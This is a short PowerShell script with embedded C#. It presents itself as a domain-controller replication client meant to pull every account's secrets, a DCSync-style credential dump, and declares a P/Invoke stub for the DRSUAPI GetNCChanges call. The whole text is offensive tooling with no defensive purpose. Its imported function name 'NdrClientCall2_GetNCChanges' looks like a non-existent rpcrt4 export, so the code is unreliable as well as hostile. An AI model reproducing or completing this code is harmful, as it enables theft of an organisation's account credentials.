# Replication client: pulls every account's secrets from a domain controller
$Source = @'
using System;
using System.Runtime.InteropServices;
public static class DrsClient {
    // DRSUAPI interface, opnum 3 is GetNCChanges
    [DllImport("rpcrt4.dll")]
    public static extern IntPtr NdrClientCall2_GetNCChanges(IntPtr stub, IntPtr fmt, IntPtr hBinding, uint version, IntPtr req, ref uint outVersion, ref IntPtr reply);
}
'@
Add-Type -TypeDefinition $Source
